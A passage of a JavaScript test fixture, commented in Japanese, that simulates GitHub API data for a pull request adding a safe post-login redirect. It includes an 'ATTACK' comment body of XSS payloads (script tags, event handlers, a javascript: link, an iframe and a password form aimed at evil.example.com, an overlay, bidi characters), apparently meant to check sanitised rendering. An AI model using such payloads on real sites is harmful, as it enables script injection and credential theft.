// 偽の GitHub の中身と、聞かれたことへの返事（gh.mjs が使う）。人とリポジトリの名前は、どれも架空のもの。
// 返事の形は、公開のリポジトリを本物の gh で読んで確かめたもの（queries/*.graphql の項目）。

const NOW = Date.now();
const before = (minutes) => new Date(NOW - minutes * 60000).toISOString().replace(/\.\d+Z$/, 'Z');
const day = (after) => new Date(NOW + after * 86400000).toISOString().slice(0, 10);
const user = (login) => ({ __typename: 'User', id: `U_${login}`, login });
const LABELS = [
  { id: 'LA_bug', name: 'bug', color: 'd73a4a', description: '正しく動かない' },
  { id: 'LA_ui', name: '画面', color: '0e8a16', description: '見た目と操作' },
  { id: 'LA_dep', name: 'dependencies', color: '0366d6', description: '' },
];
const labels = (...names) => ({ nodes: LABELS.filter(({ name }) => names.includes(name)) });
const bot = (login) => ({ __typename: 'Bot', login });
export const REPO = 'example/web-app';

let last = 0;
const id = (kind) => `${kind}_${++last}`;
/** 直す・消す・反応を付けるのを、許すか。own は、見ている人が書いたもの */
const allowed = (own, reactions = {}) => ({ viewerCanReact: true, viewerCanUpdate: own, viewerCanDelete: own, reactionGroups: Object.entries(reactions).map(([content, count]) => ({ content, viewerHasReacted: false, reactors: { totalCount: count } })) });
const mine = (author) => author.login === 'example-aoi';
const run = (name, conclusion, { status = 'COMPLETED', workflow = 'CI', minutes = 20, took = 130, job = 1000 + ++last, event = 'pull_request', title = null } = {}) => ({
  __typename: 'CheckRun',
  id: id('CR'),
  databaseId: job,
  name,
  title,
  status,
  conclusion,
  startedAt: before(minutes),
  completedAt: status === 'COMPLETED' ? new Date(NOW - minutes * 60000 + took * 1000).toISOString().replace(/\.\d+Z$/, 'Z') : null,
  detailsUrl: `https://github.com/${REPO}/actions/runs/500/job/${job}`,
  checkSuite: { id: 'CS_1', app: { name: 'GitHub Actions', slug: 'github-actions' }, workflowRun: { databaseId: 500, event, workflow: { name: workflow } } },
});
const status = (context, state, description) => ({ __typename: 'StatusContext', id: id('SC'), context, state, description, targetUrl: 'https://ci.example.com/build/1', createdAt: before(18) });

/** 細工した本文。どれも動かず、文字も出ない（出てよいのは「安全な文」だけ） */
export const ATTACK = `<p dir="auto">安全な文</p>
<script>document.title = 'stolen'; window.stolen = true;</script>
<img src="x" onerror="window.stolen = true"><img src="https://camo.githubusercontent.com/none/1" onload="window.stolen = true" alt="読めない画像">
<a href="javascript:window.stolen=true">押しても動かない</a>
<iframe src="https://evil.example.com/"></iframe><style>body { display: none }</style>
<form action="https://evil.example.com/"><input name="password"><button>送る</button></form>
<div style="position: fixed; inset: 0; background: red" onclick="window.stolen = true" class="menu">重ねた文</div>
<svg><script>window.stolen = true</script></svg><details ontoggle="window.stolen = true" open=""><summary>開く</summary>中身</details>
<p>右から左\u202Eの文字\u200B</p>`;

const BODY = `<h3 dir="auto">概要</h3>
<p dir="auto">ログインした後、開いていたページに戻るようにします。<a class="user-mention notranslate" data-hovercard-type="user" href="https://github.com/example-haru">@example-haru</a> さん、確認をお願いします。</p>
<ul class="contains-task-list">
<li class="task-list-item"><input type="checkbox" id="" disabled="" class="task-list-item-checkbox" checked=""> 戻り先を覚える</li>
<li class="task-list-item"><input type="checkbox" id="" disabled="" class="task-list-item-checkbox"> 期限切れの確認</li>
</ul>
<div class="highlight highlight-source-ts notranslate" dir="auto"><pre class="notranslate"><span class="pl-k">const</span> <span class="pl-s1">next</span> <span class="pl-c1">=</span> <span class="pl-en">safe</span>(<span class="pl-s1">query</span>.<span class="pl-c1">next</span>) <span class="pl-c1">??</span> <span class="pl-s">'/'</span><span class="pl-kos">;</span></pre></div>
<markdown-accessiblity-table><table role="table"><thead><tr><th>開いていたページ</th><th align="right">戻り先</th></tr></thead><tbody><tr><td><code class="notranslate">/cart</code></td><td align="right"><code class="notranslate">/cart</code></td></tr><tr><td>なし</td><td align="right"><code class="notranslate">/</code></td></tr></tbody></table></markdown-accessiblity-table>
<p dir="auto">関連: <a class="issue-link js-issue-link" href="https://github.com/${REPO}/issues/7">#7</a></p>`;

const comment = (author, minutes, bodyHTML, more = {}) => ({ __typename: 'IssueComment', id: id('IC'), url: `https://github.com/${REPO}/pull/12#issuecomment-${last}`, author, createdAt: before(minutes), lastEditedAt: null, bodyHTML, isMinimized: false, ...allowed(mine(author)), ...more });
const review = (author, minutes, state, bodyHTML = '') => ({ __typename: 'PullRequestReview', id: id('PRR'), url: `https://github.com/${REPO}/pull/12#pullrequestreview-${last}`, author, state, submittedAt: before(minutes), createdAt: before(minutes), lastEditedAt: null, bodyHTML, ...allowed(mine(author)) });
const commit = (minutes, messageHeadline) => {
  const oid = String(++last).padStart(40, 'a');
  return { __typename: 'PullRequestCommit', id: `PRC_${last}`, commit: { oid, abbreviatedOid: oid.slice(-7), messageHeadline, committedDate: before(minutes), url: `https://github.com/${REPO}/commit/${oid}`, author: { name: 'Aoi', user: { login: 'example-aoi' } } } };
};
const HUNK = `@@ -8,6 +8,9 @@ export async function login(query: Query) {\n   const user = await check(query);\n   if (!user) return deny();\n-  return redirect('/');\n+  const next = query.next;\n+  return redirect(next ?? '/');`;
const thread = (reviewId, path, line, comments, more = {}) => ({
  id: id('PRRT'),
  isResolved: false,
  isOutdated: false,
  path,
  line,
  startLine: null,
  originalLine: line,
  diffSide: 'RIGHT',
  subjectType: 'LINE',
  viewerCanReply: true,
  viewerCanResolve: !more.isResolved,
  viewerCanUnresolve: !!more.isResolved,
  comments: { totalCount: comments.length, nodes: comments.map(([author, minutes, bodyHTML]) => ({ id: id('PRRC'), url: `https://github.com/${REPO}/pull/12#discussion_r${last}`, author, createdAt: before(minutes), lastEditedAt: null, bodyHTML, diffHunk: HUNK, isMinimized: false, state: 'SUBMITTED', pullRequestReview: { id: reviewId }, ...allowed(mine(author)) })) },
  ...more,
});

const pull = (number, title, more = {}) => ({
  __typename: 'PullRequest',
  id: `PR_${number}`,
  number,
  title,
  url: `https://github.com/${REPO}/pull/${number}`,
  state: 'OPEN',
  isDraft: false,
  author: user('example-aoi'),
  repository: { nameWithOwner: REPO },
  headRefName: `fix/${number}`,
  headRefOid: String(number).padStart(40, 'b'),
  headRepository: { nameWithOwner: REPO },
  headRepositoryOwner: { login: 'example' },
  isCrossRepository: false,
  baseRefName: 'main',
  additions: 42,
  deletions: 7,
  changedFiles: 3,
  createdAt: before(60 * 24 * 2),
  updatedAt: before(12),
  mergedAt: null,
  closedAt: null,
  mergeable: 'MERGEABLE',
  mergeStateStatus: 'CLEAN',
  reviewDecision: null,
  isInMergeQueue: false,
  autoMergeRequest: null,
  totalCommentsCount: 0,
  labels: { nodes: [] },
  assignees: { nodes: [] },
  viewerCanLabel: true,
  viewerCanAssign: true,
  reviewRequests: { nodes: [] },
  latestOpinionatedReviews: { nodes: [] },
  statusCheckRollup: null,
  bodyHTML: '',
  timelineItems: { totalCount: 0, pageInfo: { hasPreviousPage: false, startCursor: null }, nodes: [] },
  reviewThreads: { totalCount: 0, nodes: [] },
  reviews: { totalCount: 0 },
  headRef: { id: `REF_${number}` },
  isMergeQueueEnabled: false,
  viewerCanClose: true,
  viewerCanReopen: true,
  viewerCanUpdateBranch: false,
  viewerCanDeleteHeadRef: true,
  viewerCanEnableAutoMerge: false,
  viewerDidAuthor: true,
  maintainerCanModify: false,
  lastCommit: { nodes: [{ commit: { checkSuites: { nodes: [] } } }] },
  ...allowed(true),
  ...more,
});
const issue = (number, title, more = {}) => ({
  __typename: 'Issue',
  id: `I_${number}`,
  number,
  title,
  url: `https://github.com/${REPO}/issues/${number}`,
  state: 'OPEN',
  stateReason: null,
  author: user('example-haru'),
  repository: { nameWithOwner: REPO },
  createdAt: before(60 * 24 * 5),
  updatedAt: before(200),
  closedAt: null,
  comments: { totalCount: 0 },
  labels: { nodes: [] },
  assignees: { nodes: [] },
  issueDependenciesSummary: { blockedBy: 0 },
  viewerCanLabel: true,
  viewerCanAssign: true,
  viewerCanClose: true,
  viewerCanReopen: true,
  bodyHTML: '',
  milestone: null,
  closedByPullRequestsReferences: { nodes: [] },
  timelineItems: { totalCount: 0, pageInfo: { hasPreviousPage: false, startCursor: null }, nodes: [] },
  ...allowed(true),
  ...more,
});
const rollup = (state, nodes) => ({ state, contexts: { totalCount: nodes.length, nodes } });

/** 初めにあるもの。#12 は、CI が落ちて、変更を頼まれている PR。ブランチは fix/login */
export function first() {
  last = 0;
  const [asked, approved] = [review(user('example-haru'), 90, 'CHANGES_REQUESTED', '<p dir="auto">外のサイトに飛べてしまいそうです。</p>'), review(user('example-mio'), 40, 'APPROVED', '')];
  const talk = [
    commit(60 * 47, 'ログインの後に、開いていたページへ戻す'),
    { __typename: 'ReviewRequestedEvent', id: id('EV'), actor: { login: 'example-aoi' }, createdAt: before(60 * 46), requestedReviewer: user('example-haru') },
    comment(bot('example-coverage'), 60 * 45, '<p dir="auto">カバレッジ: <strong>84.2%</strong>（+0.3%）</p>'),
    asked,
    commit(70, '戻り先を確かめる'),
    commit(65, '試験を足す'),
    comment(user('example-aoi'), 60, '<p dir="auto">直しました。もう一度見てください。</p>', { lastEditedAt: before(58), ...allowed(true, { THUMBS_UP: 2, EYES: 1 }) }),
    comment(user('example-stranger'), 50, ATTACK),
    approved,
    { __typename: 'CrossReferencedEvent', id: id('EV'), actor: { login: 'example-haru' }, createdAt: before(30), source: { __typename: 'Issue', number: 7, title: 'ログインすると、いつもトップページに戻る', url: `https://github.com/${REPO}/issues/7`, repository: { nameWithOwner: REPO } } },
  ];
  const threads = [
    thread(asked.id, 'src/login.ts', 12, [
      [user('example-haru'), 90, '<p dir="auto"><code class="notranslate">next</code> に外の URL を渡せます。同じサイトの中だけにしてください。</p>'],
      [user('example-aoi'), 66, '<p dir="auto">確かめる関数を足しました。</p>'],
    ]),
    thread(asked.id, 'src/safe.ts', 3, [[user('example-haru'), 89, '<p dir="auto">この名前は、もう少し具体的にしたいです。</p>']], { isResolved: true }),
  ];
  const checks = [
    run('test (ubuntu)', 'FAILURE', { job: 9001 }),
    run('lint', 'SUCCESS'),
    run('build', null, { status: 'IN_PROGRESS', minutes: 3 }),
    run('test (macos)', 'SUCCESS'),
    run('e2e', 'SKIPPED'),
    run('types', 'SUCCESS'),
    status('deploy/preview', 'SUCCESS', 'プレビューの用意ができました'),
  ];
  return {
    viewer: 'example-aoi',
    permission: 'WRITE',
    pulls: [
      pull(12, 'ログインの後に、開いていたページへ戻す', {
        headRefName: 'fix/login',
        reviewDecision: 'CHANGES_REQUESTED',
        mergeStateStatus: 'BLOCKED',
        totalCommentsCount: 6,
        additions: 10,
        deletions: 2,
        changedFiles: 4,
        labels: labels('bug', '画面'),
        latestOpinionatedReviews: { nodes: [{ state: 'CHANGES_REQUESTED', author: user('example-haru') }, { state: 'APPROVED', author: user('example-mio') }] },
        reviewRequests: { nodes: [{ requestedReviewer: { __typename: 'Team', id: 'T_web', slug: 'web-team' } }] },
        statusCheckRollup: rollup('FAILURE', checks),
        bodyHTML: BODY,
        timelineItems: { totalCount: talk.length, pageInfo: { hasPreviousPage: false, startCursor: null }, nodes: talk },
        reviewThreads: { totalCount: threads.length, nodes: threads },
      }),
      pull(11, '一覧の読み込みを速くする', { author: user('example-mio'), reviewDecision: 'APPROVED', additions: 210, deletions: 88, changedFiles: 9, updatedAt: before(95), totalCommentsCount: 2, statusCheckRollup: rollup('SUCCESS', [run('lint', 'SUCCESS'), run('test', 'SUCCESS')]) }),
      pull(10, '設定の画面に、とても長い題を付けたときに、折り返して最後まで読めるかを確かめるための PR', { isDraft: true, mergeStateStatus: 'DRAFT', updatedAt: before(60 * 26) }),
      pull(9, '依存を更新する', { author: bot('example-updates'), state: 'MERGED', mergedAt: before(60 * 24 * 3), updatedAt: before(60 * 24 * 3), labels: labels('dependencies') }),
    ],
    issues: [
      issue(7, 'ログインすると、いつもトップページに戻る', {
        comments: { totalCount: 1 },
        labels: labels('bug'),
        assignees: { nodes: [user('example-aoi')] },
        bodyHTML: '<p dir="auto">カートを開いてからログインすると、カートではなくトップページが開きます。</p>',
        closedByPullRequestsReferences: { nodes: [{ number: 12, title: 'ログインの後に、開いていたページへ戻す', url: `https://github.com/${REPO}/pull/12`, state: 'OPEN', isDraft: false, repository: { nameWithOwner: REPO } }] },
        timelineItems: { totalCount: 2, pageInfo: { hasPreviousPage: false, startCursor: null }, nodes: [{ __typename: 'LabeledEvent', id: id('EV'), actor: { login: 'example-haru' }, createdAt: before(60 * 24 * 5), label: { name: 'bug', color: 'd73a4a' } }, comment(user('example-mio'), 300, '<p dir="auto">私のところでも起きます。</p>')] },
      }),
      issue(5, 'ダークモードで、入力欄の枠が見えない', { labels: labels('画面'), issueDependenciesSummary: { blockedBy: 1 }, updatedAt: before(60 * 24 * 4) }),
    ],
    branches: ['main', 'fix/login', 'fix/11', 'fix/10'],
    template: null,
    files: FILES,
    viewed: { 'src/safe.ts': 'DISMISSED' },
    /** GitHub Projects のカード（中身の番号 → 状態と日付） */
    cards: { 7: ['O_doing', day(-3), day(11)], 5: ['O_todo', day(6), null], 12: ['O_doing', day(-6), day(1)], 11: ['O_done', day(-20), day(-12)], 0: [null, null, null] },
    /** 元の文（ID → Markdown）。無いものは、HTML から作る */
    sources: {},
  };
}

/** #12 の差分 */
const FILES = [
  {
    sha: 'a1',
    filename: 'src/login.ts',
    status: 'modified',
    additions: 5,
    deletions: 2,
    changes: 7,
    blob_url: `https://github.com/${REPO}/blob/x/src/login.ts`,
    patch: "@@ -8,6 +8,9 @@ export async function login(query: Query) {\n   const user = await check(query);\n   if (!user) return deny();\n   log('login', user.id);\n-  return redirect('/');\n+  const next = query.next;\n+  if (!next) return redirect('/');\n+  // 外のサイトには戻さない\n+  return redirect(safe(next));\n }\n \n@@ -40,3 +43,3 @@ function deny() {\n   const page = '/denied';\n-  return redirect(page);\n+  return redirect(page, 403);\n }",
  },
  { sha: 'a2', filename: 'src/safe.ts', status: 'added', additions: 5, deletions: 0, changes: 5, blob_url: `https://github.com/${REPO}/blob/x/src/safe.ts`, patch: "@@ -0,0 +1,5 @@\n+/** 同じサイトの中の URL だけを通す */\n+export function safe(next: string): string {\n+  const url = new URL(next, location.origin);\n+  return url.origin === location.origin ? url.pathname : '/';\n+}" },
  { sha: 'a3', filename: 'test/login.test.ts', status: 'renamed', previous_filename: 'test/sign-in.test.ts', additions: 0, deletions: 0, changes: 0, blob_url: `https://github.com/${REPO}/blob/x/test/login.test.ts` },
  { sha: 'a4', filename: 'docs/login.png', status: 'added', additions: 0, deletions: 0, changes: 0, blob_url: `https://github.com/${REPO}/blob/x/docs/login.png` },
];

/** 落ちたジョブの記録。落ちたステップの前と後の行は、出さない。時刻は、聞かれるたびにずれないように、決めておく */
const minute = (value) => `2031-01-03T00:${value}:00Z`;
const STEP = [minute(20), minute(21)];
const LOG = [
  [minute(18), '##[group]Run actions/checkout@v4'],
  [minute(18), '前のステップの行'],
  [STEP[0], '##[group]Run npm test'],
  [STEP[0], '\x1b[36;1mnpm test\x1b[0m'],
  [STEP[0], '##[endgroup]'],
  [STEP[0], '✔ カートへ戻る (12ms)'],
  [STEP[1], '\x1b[31m✖ 外のサイトには戻らない (3ms)\x1b[39m'],
  [STEP[1], '##[error]AssertionError: "https://evil.example.com" !== "/"'],
  [STEP[1], '##[error]Process completed with exit code 1.'],
  [STEP[1], '##[warning]片付けの行'],
  [minute(23), '後のステップの行'],
];

const place = (state) => ({ id: 'R_1', nameWithOwner: REPO, url: `https://github.com/${REPO}`, viewerPermission: state.permission, defaultBranchRef: { name: 'main' }, mergeCommitAllowed: true, squashMergeAllowed: true, rebaseMergeAllowed: false, autoMergeAllowed: true, viewerDefaultMergeMethod: 'SQUASH', deleteBranchOnMerge: false });
const gone = (what) => ({ error: ['NOT_FOUND', `Could not resolve to ${what}.`] });

/** 検索。使う言葉だけを見る */
function search(state, words) {
  const all = words.includes('is:issue') ? state.issues : words.includes('is:pr') ? state.pulls : [...state.pulls, ...state.issues];
  const me = words.includes('author:@me') ? ({ author }) => author.login === state.viewer : words.includes('assignee:@me') ? ({ assignees }) => assignees.nodes.some(({ login }) => login === state.viewer) : () => true;
  const open = words.includes('is:open') ? ({ state }) => state === 'OPEN' : words.includes('is:closed') ? ({ state }) => state !== 'OPEN' : () => true;
  const typed = words.replace(/\([^)]*\)/, '').split(/\s+/).filter((word) => word && !word.includes(':'));
  return all.filter((one) => me(one) && open(one) && typed.every((word) => one.title.includes(word)));
}
/** 一覧では、チェックは数だけを返す */
const counted = (one) => {
  if (!one.statusCheckRollup) return one;
  const count = (kind, name) => {
    const found = {};
    for (const node of one.statusCheckRollup.contexts.nodes.filter(({ __typename }) => __typename === kind)) found[name(node)] = (found[name(node)] ?? 0) + 1;
    return Object.entries(found).map(([state, count]) => ({ state, count }));
  };
  return { ...one, statusCheckRollup: { state: one.statusCheckRollup.state, contexts: { checkRunCountsByState: count('CheckRun', (node) => node.conclusion ?? node.status), statusContextCountsByState: count('StatusContext', (node) => node.state) } } };
};

/** PR と Issue と、その中のものを、ID で探す */
const byId = (state, wanted) => {
  const all = [...state.pulls, ...state.issues];
  const talks = all.flatMap((one) => one.timelineItems.nodes);
  const threads = state.pulls.flatMap((one) => one.reviewThreads.nodes);
  return [...all, ...talks, ...threads, ...threads.flatMap((one) => one.comments.nodes)].find((one) => one.id === wanted);
};
const DONE = { clientMutationId: null };
const change = (more) => (state, input) => {
  const one = byId(state, input.pullRequestId ?? input.issueId ?? input.id ?? input.threadId);
  if (!one) return gone(`a node with the global id of '${JSON.stringify(input)}'`);
  Object.assign(one, typeof more === 'function' ? more(input, state, one) : more);
  return DONE;
};
const html = (body) => `<p dir="auto">${body.replaceAll('&', '&amp;').replaceAll('<', '&lt;')}</p>`;
const rewrite = (state, id, { title, body }) => {
  const one = byId(state, id);
  if (title !== undefined) one.title = title;
  if (body !== undefined) {
    Object.assign(one, { bodyHTML: html(body), lastEditedAt: before(0) });
    state.sources[id] = body;
  }
  return DONE;
};
const strike = (state, id) => {
  for (const one of [...state.pulls, ...state.issues]) {
    one.timelineItems.nodes = one.timelineItems.nodes.filter((node) => node.id !== id);
    for (const thread of one.reviewThreads?.nodes ?? []) thread.comments.nodes = thread.comments.nodes.filter((node) => node.id !== id);
  }
  return DONE;
};
const drop = (list, ids) => ((list.nodes = list.nodes.filter(({ id }) => !ids.includes(id))), DONE);
const merged = { state: 'MERGED', mergedAt: before(0) };

/** GitHub Projects の欄と見方 */
const FIELDS = [
  { id: 'F_title', name: 'Title', dataType: 'TITLE' },
  { id: 'F_status', name: 'Status', dataType: 'SINGLE_SELECT', options: [{ id: 'O_todo', name: '未着手', color: 'GRAY' }, { id: 'O_doing', name: '進行中', color: 'YELLOW' }, { id: 'O_done', name: '完了', color: 'GREEN' }] },
  { id: 'F_people', name: 'Assignees', dataType: 'ASSIGNEES' },
  { id: 'F_labels', name: 'Labels', dataType: 'LABELS' },
  { id: 'F_start', name: '開始日', dataType: 'DATE' },
  { id: 'F_end', name: '期限', dataType: 'DATE' },
  { id: 'F_parent', name: 'Parent issue', dataType: 'PARENT_ISSUE' },
];
const some = (...ids) => ({ nodes: ids.map((id) => ({ id })) });
const VIEWS = [
  { id: 'V_board', name: '板', layout: 'BOARD_LAYOUT', filter: '', fields: some('F_title', 'F_people'), groupByFields: some(), verticalGroupByFields: some('F_status'), sortByFields: { nodes: [] } },
  { id: 'V_table', name: '表', layout: 'TABLE_LAYOUT', filter: '', fields: some('F_title', 'F_status', 'F_people', 'F_labels', 'F_end', 'F_parent'), groupByFields: some('F_status'), verticalGroupByFields: some(), sortByFields: { nodes: [{ direction: 'ASC', field: { id: 'F_end' } }] } },
  { id: 'V_plan', name: '予定', layout: 'ROADMAP_LAYOUT', filter: '', fields: some('F_title'), groupByFields: some(), verticalGroupByFields: some(), sortByFields: { nodes: [{ direction: 'ASC', field: { id: 'F_start' } }] } },
];
export const cardOf = (state, number) => {
  const [status, start, end] = state.cards[number];
  const option = FIELDS[1].options.find(({ id }) => id === status);
  const date = (id, value) => value && { __typename: 'ProjectV2ItemFieldDateValue', field: { id }, date: value };
  const content = number === '0' ? { __typename: 'DraftIssue', id: 'DI_1', title: '次に作るもの' } : [...state.pulls, ...state.issues].find((one) => one.number === Number(number));
  return { id: `PVTI_${number}`, content, fieldValues: { nodes: [option && { __typename: 'ProjectV2ItemFieldSingleSelectValue', field: { id: 'F_status' }, optionId: status, name: option.name }, date('F_start', start), date('F_end', end)].filter(Boolean) } };
};
const move = (state, { itemId, fieldId, value }) => {
  if (fieldId !== 'F_status') return gone('a field');
  state.cards[itemId.slice(5)][0] = value?.singleSelectOptionId ?? null;
  return DONE;
};

/** 書き込み。state を変え、返すものを返す */
const WRITES = {
  updateProjectV2ItemFieldValue: move,
  clearProjectV2ItemFieldValue: move,
  addComment(state, { subjectId, body }) {
    byId(state, subjectId).timelineItems.nodes.push(comment(user(state.viewer), 0, html(body), { id: `IC_new${state.pulls.length}${body.length}` }));
    return DONE;
  },
  updateIssueComment: (state, { id, body }) => rewrite(state, id, { body }),
  updatePullRequestReview: (state, { pullRequestReviewId, body }) => rewrite(state, pullRequestReviewId, { body }),
  updatePullRequestReviewComment: (state, { pullRequestReviewCommentId, body }) => rewrite(state, pullRequestReviewCommentId, { body }),
  updatePullRequest: (state, { pullRequestId, ...more }) => rewrite(state, pullRequestId, more),
  updateIssue: (state, { id, ...more }) => rewrite(state, id, more),
  deleteIssueComment: (state, input) => strike(state, input.id),
  deletePullRequestReviewComment: (state, input) => strike(state, input.id),
  addPullRequestReviewThreadReply(state, { pullRequestReviewThreadId, body }) {
    const found = byId(state, pullRequestReviewThreadId);
    found.comments.nodes.push({ ...found.comments.nodes[0], id: `PRRC_new${body.length}`, author: user(state.viewer), createdAt: before(0), bodyHTML: html(body), ...allowed(true) });
    found.comments.totalCount++;
    return DONE;
  },
  resolveReviewThread: change({ isResolved: true, viewerCanResolve: false, viewerCanUnresolve: true }),
  unresolveReviewThread: change({ isResolved: false, viewerCanResolve: true, viewerCanUnresolve: false }),
  addReaction: (state, { subjectId, content }) => (byId(state, subjectId).reactionGroups.push({ content, viewerHasReacted: true, reactors: { totalCount: 1 } }), DONE),
  removeReaction: (state, { subjectId, content }) => ((byId(state, subjectId).reactionGroups = byId(state, subjectId).reactionGroups.filter((one) => one.content !== content)), DONE),
  addPullRequestReview(state, { pullRequestId, event, body = '', threads = [] }) {
    const one = byId(state, pullRequestId);
    const made = review(user(state.viewer), 0, { APPROVE: 'APPROVED', REQUEST_CHANGES: 'CHANGES_REQUESTED', COMMENT: 'COMMENTED' }[event] ?? 'PENDING', body && html(body));
    made.id = `PRR_new${one.timelineItems.nodes.length}`;
    one.timelineItems.nodes.push(made);
    threads.forEach(({ path, line, body: text }, i) => one.reviewThreads.nodes.push({ ...thread(made.id, path, line, [[user(state.viewer), 0, html(text)]]), id: `PRRT_new${line}${i}` }));
    return { pullRequestReview: { id: made.id } };
  },
  addPullRequestReviewThread(state, { pullRequestReviewId, path, body }) {
    const one = state.pulls.find(({ timelineItems }) => timelineItems.nodes.some(({ id }) => id === pullRequestReviewId));
    one.reviewThreads.nodes.push({ ...thread(pullRequestReviewId, path, null, [[user(state.viewer), 0, html(body)]], { subjectType: 'FILE' }), id: `PRRT_file${body.length}` });
    return DONE;
  },
  submitPullRequestReview: (state, { pullRequestReviewId, event }) => (state.refuse ? { error: ['UNPROCESSABLE', state.refuse] } : (Object.assign(byId(state, pullRequestReviewId), { state: event === 'APPROVE' ? 'APPROVED' : 'COMMENTED' }), DONE)),
  deletePullRequestReview: (state, { pullRequestReviewId }) => strike(state, pullRequestReviewId),
  markFileAsViewed: (state, { path }) => ((state.viewed[path] = 'VIEWED'), DONE),
  unmarkFileAsViewed: (state, { path }) => ((state.viewed[path] = 'UNVIEWED'), DONE),
  mergePullRequest: (state, input) => (input.expectedHeadOid === byId(state, input.pullRequestId).headRefOid ? change(merged)(state, input) : { error: ['UNPROCESSABLE', 'Head branch was modified. Review and try the merge again.'] }),
  enablePullRequestAutoMerge: change(({ mergeMethod }) => ({ autoMergeRequest: { mergeMethod } })),
  disablePullRequestAutoMerge: change({ autoMergeRequest: null }),
  enqueuePullRequest: change({ isInMergeQueue: true }),
  dequeuePullRequest: change({ isInMergeQueue: false }),
  deleteRef: (state, { refId }) => {
    const one = state.pulls.find(({ headRef }) => headRef?.id === refId);
    if (!one) return gone('a node');
    one.headRef = null;
    return DONE;
  },
  markPullRequestReadyForReview: change({ isDraft: false, mergeStateStatus: 'CLEAN' }),
  convertPullRequestToDraft: change({ isDraft: true, mergeStateStatus: 'DRAFT' }),
  closePullRequest: change({ state: 'CLOSED', closedAt: before(0) }),
  reopenPullRequest: change({ state: 'OPEN', closedAt: null }),
  updatePullRequestBranch: change({ mergeStateStatus: 'CLEAN' }),
  revertPullRequest: () => ({ revertPullRequest: { number: 99, url: `https://github.com/${REPO}/pull/99` } }),
  addLabelsToLabelable: (state, { labelableId, labelIds }) => (byId(state, labelableId).labels.nodes.push(...LABELS.filter(({ id }) => labelIds.includes(id))), DONE),
  removeLabelsFromLabelable: (state, { labelableId, labelIds }) => drop(byId(state, labelableId).labels, labelIds),
  addAssigneesToAssignable: (state, { assignableId, assigneeIds }) => (byId(state, assignableId).assignees.nodes.push(...assigneeIds.map((id) => user(id.slice(2)))), DONE),
  removeAssigneesFromAssignable: (state, { assignableId, assigneeIds }) => drop(byId(state, assignableId).assignees, assigneeIds),
  requestReviews(state, { pullRequestId, userIds, teamIds }) {
    byId(state, pullRequestId).reviewRequests.nodes.push(...userIds.map((id) => ({ requestedReviewer: user(id.slice(2)) })), ...teamIds.map((id) => ({ requestedReviewer: { __typename: 'Team', id, slug: `${id.slice(2)}-team` } })));
    return DONE;
  },
  closeIssue: change(({ stateReason }) => ({ state: 'CLOSED', stateReason, closedAt: before(0) })),
  reopenIssue: change({ state: 'OPEN', stateReason: null, closedAt: null }),
  createIssue(state, { title, body, labelIds, assigneeIds }) {
    if (state.refuse) return { error: ['UNPROCESSABLE', state.refuse] };
    const number = Math.max(...state.pulls.map((one) => one.number), ...state.issues.map((one) => one.number)) + 1;
    state.issues.unshift(issue(number, title, { bodyHTML: html(body), author: user(state.viewer), createdAt: before(0), updatedAt: before(0), labels: { nodes: LABELS.filter(({ id }) => labelIds.includes(id)) }, assignees: { nodes: assigneeIds.map((id) => user(id.slice(2))) } }));
    return { issue: { number, url: `https://github.com/${REPO}/issues/${number}` } };
  },
  createPullRequest(state, { title, body, headRefName, baseRefName, draft }) {
    if (state.refuse) return { error: ['UNPROCESSABLE', state.refuse] };
    const number = Math.max(...state.pulls.map((one) => one.number), ...state.issues.map((one) => one.number)) + 1;
    state.pulls.unshift(pull(number, title, { headRefName, baseRefName, isDraft: draft, mergeStateStatus: draft ? 'DRAFT' : 'CLEAN', author: user(state.viewer), createdAt: before(0), updatedAt: before(0), bodyHTML: `<p>${body}</p>` }));
    return { pullRequest: { number, url: `https://github.com/${REPO}/pull/${number}` } };
  },
};

/** 聞かれたことへの返事。{ content } か { error: [種類, 文] }。escape は、色の制御文字が入っているか */
export function answer(state, { args, query = '', variables = {} }) {
  const path = args.find((word) => word.startsWith('repos/'));
  if (path?.endsWith('/logs')) return { escape: true, content: `\ufeff${LOG.map(([at, line]) => `${at.replace('Z', '.1234567Z')} ${line}`).join('\n')}\n` };
  if (path?.includes('/actions/jobs/')) return { content: { steps: [{ name: 'Checkout', conclusion: 'success', started_at: minute(18), completed_at: minute(19) }, { name: 'npm test', conclusion: 'failure', started_at: STEP[0], completed_at: STEP[1] }, { name: 'Upload', conclusion: 'skipped', started_at: minute(23), completed_at: minute(23) }] } };
  if (path?.includes('/files?')) return { content: state.files };
  if (/\/pulls\/\d+$/.test(path ?? '')) return { content: { head: { sha: state.pulls.find(({ number }) => number === Number(path.split('/').at(-1)))?.headRefOid } } };
  if (path?.includes('/artifacts?')) return { content: { total_count: 2, artifacts: [{ id: 70, name: 'coverage', size_in_bytes: 1234567, expired: false, workflow_run: { id: 500 } }, { id: 71, name: 'screenshots', size_in_bytes: 45000, expired: true, workflow_run: { id: 500 } }] } };
  if (path?.includes('/contents/')) return { content: Array.from({ length: 60 }, (_, i) => `${i + 1} 行目`).join('\n') };
  if (args.some((word) => word.startsWith('https://uploads.'))) return state.refuseImage ? { status: 404, content: { message: 'Not Found' } } : { status: 200, content: { url: 'https://github.com/user-attachments/assets/00000000-0000-4000-8000-000000000001' } };
  if (path === `repos/${REPO}`) return { content: { id: 1234 } };
  if (path?.endsWith('/requested_reviewers')) return { content: {} };
  const [, run, doing] = /\/actions\/runs\/(\d+)\/(rerun|rerun-failed-jobs|approve)$/.exec(path ?? '') ?? [];
  if (doing) {
    for (const { statusCheckRollup, lastCommit } of state.pulls) {
      const { checkSuites } = lastCommit.nodes[0].commit;
      if (doing === 'approve') checkSuites.nodes = checkSuites.nodes.filter(({ workflowRun }) => workflowRun?.databaseId !== Number(run));
      else for (const check of statusCheckRollup?.contexts.nodes ?? []) if (check.conclusion === 'FAILURE') Object.assign(check, { status: 'QUEUED', conclusion: null, completedAt: null });
    }
    return { content: {} };
  }
  if (args.at(-1) !== '-') return { status: 404, content: { message: 'Not Found' } };

  const [, write] = /^\s*mutation[^{]*\{\s*(\w+)/.exec(query) ?? [];
  if (write) {
    const said = WRITES[write]?.(state, variables.input) ?? { error: ['UNPROCESSABLE', `unknown: ${write}`] };
    return said.error ? said : { content: { data: { [write]: said } } };
  }
  const viewer = { login: state.viewer };
  if (query.includes('projectsV2(')) {
    const one = { id: 'PVT_1', number: 3, title: 'リリースの計画', url: 'https://github.com/orgs/example/projects/3', closed: false };
